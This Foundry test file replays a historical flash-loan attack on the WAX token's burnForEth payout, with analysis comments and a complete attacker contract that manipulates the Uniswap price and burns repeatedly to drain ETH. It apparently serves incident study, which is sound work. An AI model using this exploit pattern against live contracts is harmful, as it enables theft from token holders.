// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~4.598 ETH paid out of the WAX contract for burns; the attacker kept 4.041 WETH
// Attacker : https://etherscan.io/address/0xdab93063da80ce5cc9ec57cc224c359cf03ff84f
// Attack Contract : https://etherscan.io/address/0x6bd56a21407fcfd9c94a8c1a6877e68f13cfa3b9
// Vulnerable Contract : https://etherscan.io/address/0xff0679b451d5ce3835acadb8cbbbb15bf85e4283
// Attack Tx : https://etherscan.io/tx/0x3fafe1279230a69b064e8926818d77fcaa9c021644edd87fd6915b8287153e80

// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0xff0679b451d5ce3835acadb8cbbbb15bf85e4283#code (Wax.burnForEth)
// WAX/WETH Uniswap V2 pair : https://etherscan.io/address/0x1292ebab5cf026c20a355faac7f8ea9b87f0954a

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133837664722018704
//
// Wax.burnForEth(amount) burns the caller's WAX and pays ETH out of the WAX contract's own balance:
//     uint256[] memory a = router.getAmountsOut(amount, [WAX, WETH]);   // the Uniswap V2 pair's spot price
//     cap = address(this).balance <= 1 ether ? burnSub1EthCap : address(this).balance / burnCapDivisor;
//     require(a[1] <= cap); transferToAddressETH(msg.sender, a[1]); _burn(msg.sender, amount);
// The payout is the pair's current price for the burned WAX, and the only limit is a share of the contract's balance
// per call, so a caller who has just pushed the WAX price up can burn many times in one transaction at that price.
//
// The attacker flash-borrows 10 WETH from Balancer, buys WAX with it, and calls burnForEth 25 times, each time with as
// much WAX as the cap pays for at the pushed price (or the rest of its WAX). It sells the WAX left back into the pair,
// wraps the ETH and repays the loan. The burns pay out 4.598175870219422038 ETH and the attacker keeps
// 4.041303792968112817 WETH, both equal to the attack transaction to the wei (the ETH the attack contract wrapped and
// the WETH it sent to the attacker). The WAX contract's ETH balance falls by less (4.495 ETH) because in the same
// transaction it sells its own fee WAX for 0.204 ETH and spends 0.102 ETH of it on liquidity and its fee wallet. Only the loan size (10 WETH) is taken
// from the attack; every burn amount is computed from the state.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
}

interface IWax is IERC20 {
    function burnForEth(uint256 amount) external returns (bool);
    function burnCapDivisor() external view returns (uint256);
    function burnSub1EthCap() external view returns (uint256);
}

interface IUniswapV2Router {
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] calldata tokens, uint256[] calldata amounts, bytes calldata userData) external;
}

IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IWax constant WAX = IWax(0xFf0679b451d5Ce3835AcaDB8CBbbB15Bf85E4283);
IUniswapV2Router constant ROUTER = IUniswapV2Router(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IBalancerVault constant VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

contract WAX_exp is BaseTestWithBalanceLog {
    WaxAttacker attackContract;

    function setUp() public {
        // The state just before the attack transaction (the 76th of block 18_209_496).
        vm.createSelectFork("mainnet", bytes32(0x3fafe1279230a69b064e8926818d77fcaa9c021644edd87fd6915b8287153e80));
        attackContract = new WaxAttacker();
        attacker = address(attackContract);
        fundingToken = address(WETH);
        vm.label(address(WETH), "WETH");
        vm.label(address(WAX), "WAX");
        vm.label(address(ROUTER), "Uniswap V2 Router");
        vm.label(address(VAULT), "Balancer Vault");
        vm.label(0x1292EBab5cF026C20A355FaAC7F8EA9B87F0954a, "WAX/WETH pair");
    }

    function testExploit() public balanceLog {
        uint256 waxEth = address(WAX).balance;
        uint256 before = WETH.balanceOf(address(attackContract));

        attackContract.attack();

        uint256 profit = WETH.balanceOf(address(attackContract)) - before;
        emit log_named_uint("burnForEth calls", attackContract.burns());
        emit log_named_decimal_uint("ETH paid by the burns", attackContract.ethFromBurns(), 18);
        emit log_named_decimal_uint("WAX contract ETH before", waxEth, 18);
        emit log_named_decimal_uint("WAX contract ETH after", address(WAX).balance, 18);
        emit log_named_decimal_uint("Attacker WETH profit", profit, 18);
        assertEq(attackContract.ethFromBurns(), 4_598_175_870_219_422_038);
        assertEq(profit, 4_041_303_792_968_112_817);
    }
}

contract WaxAttacker {
    uint256 constant LOAN = 10 ether; // the attack's loan
    uint256 public burns;
    uint256 public ethFromBurns;

    function attack() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = LOAN;
        VAULT.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata, uint256[] calldata, bytes calldata) external {
        require(msg.sender == address(VAULT), "not vault");
        WETH.approve(address(ROUTER), type(uint256).max);
        WAX.approve(address(ROUTER), type(uint256).max);

        // 1. Push the WAX price up with the loan.
        swap(address(WETH), address(WAX), LOAN);

        // 2. Burn at the pushed price, each time for as much ETH as the cap allows.
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WAX), address(WETH));
        uint256 eth = address(this).balance;
        while (true) {
            uint256 have = WAX.balanceOf(address(this));
            uint256 bal = address(WAX).balance;
            uint256 cap = bal <= 1 ether ? WAX.burnSub1EthCap() : bal / WAX.burnCapDivisor();
            if (cap > bal) cap = bal;
            if (cap == 0 || have == 0) break;
            uint256 need = ROUTER.getAmountsIn(cap, path)[0];
            uint256 amount = need < have ? need : have;
            WAX.burnForEth(amount);
            burns++;
            if (amount == have) break;
        }
        ethFromBurns = address(this).balance - eth;

        // 3. Sell what is left, wrap the ETH and repay.
        uint256 left = WAX.balanceOf(address(this));
        if (left > 0) swap(address(WAX), address(WETH), left);
        WETH.deposit{value: ethFromBurns}();
        WETH.transfer(address(VAULT), LOAN);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }

    receive() external payable {}
}
